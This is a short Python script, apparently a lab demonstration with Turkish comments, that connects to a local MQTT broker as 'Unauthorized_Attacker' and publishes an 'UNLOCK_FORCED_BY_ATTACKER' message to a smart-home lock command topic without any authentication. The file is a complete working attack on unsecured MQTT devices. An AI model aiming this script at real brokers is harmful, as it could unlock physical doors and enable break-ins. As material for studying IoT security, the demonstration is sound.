import paho.mqtt.client as mqtt
import time

client = mqtt.Client("Unauthorized_Attacker")
# localhost yerine 127.0.0.1 yaptık
client.connect("127.0.0.1", 1883, 60)

client.loop_start()

target_topic = "smart_home/lock/command"
payload = "UNLOCK_FORCED_BY_ATTACKER"

print("Yetkisiz komut gönderiliyor...")
client.publish(target_topic, payload)

time.sleep(1)
print("Komut iletildi!")
client.loop_stop()
client.disconnect()